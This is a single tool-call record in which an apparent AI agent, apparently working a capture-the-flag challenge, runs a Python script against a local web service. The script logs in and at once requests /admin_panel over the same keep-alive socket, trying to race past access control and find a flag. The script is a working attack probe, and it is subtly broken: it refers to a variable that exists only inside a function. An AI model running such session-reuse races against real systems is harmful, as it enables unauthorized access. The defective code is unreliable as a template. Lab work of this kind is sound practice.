# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"keep-alive 交叉实验: 同连接 login 后立即发 admin_panel GET, 以及 connection reuse 竞态","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport socket, re, time\n\ndef recv_response(s):\n    s.settimeout(1.0)\n    data = b\"\"\n    try:\n        # read headers\n        while b\"\\r\\n\\r\\n\" not in data:\n            d = s.recv(65536)\n            if not d: break\n            data += d\n        # parse Content-Length\n        head, _, body = data.partition(b\"\\r\\n\\r\\n\")\n        m = re.search(rb\"Content-Length: (\\d+)\", head)\n        if m:\n            need = int(m.group(1))\n            while len(body) \u003c need:\n                d = s.recv(65536)\n                if not d: break\n                body += d\n            return head, body, True\n        return head, body, False  # connection closed or chunked\n    except socket.timeout:\n        return data, b\"\", False\n\ndef try_reuse():\n    s = socket.create_connection((\"127.0.0.1\",32881), timeout=5)\n    body = \"username=test\u0026password=test\"\n    s.sendall(f\"POST /login HTTP/1.1\\r\\nHost: 127.0.0.1:32881\\r\\nContent-Type: application/x-www-form-urlencoded\\r\\nContent-Length: {len(body)}\\r\\n\\r\\n{body}\".encode())\n    h1, b1, keep1 = recv_response(s)\n    m = re.search(rb\"Set-Cookie: session=([^;\\r\\n]+)\", h1)\n    ck = m.group(1).decode() if m else None\n    # immediate second request same socket\n    s.sendall(f\"GET /admin_panel HTTP/1.1\\r\\nHost: 127.0.0.1:32881\\r\\nCookie: session={ck}\\r\\n\\r\\n\".encode())\n    h2, b2, keep2 = recv_response(s)\n    s.close()\n    return ck, b\"errorModal\" in b2, len(b2), b\"flag{\" in b2.lower()\n\nhits = 0\nfor i in range(30):\n    try:\n        ck, modal, blen, flag = try_reuse()\n        if not modal and blen \u003e 4000:\n            print(f\"{i}: HIT blen={blen} flag={flag}\")\n            hits += 1\n        if flag:\n            print(\"FLAG!\", b2[:500])\n            break\n    except Exception as e:\n        print(i, \"err\", e)\n        break\nprint(\"keep-alive hits:\", hits, \"/30\")\nEOF"},"identifier":"keepalive_reuse_race"}
```

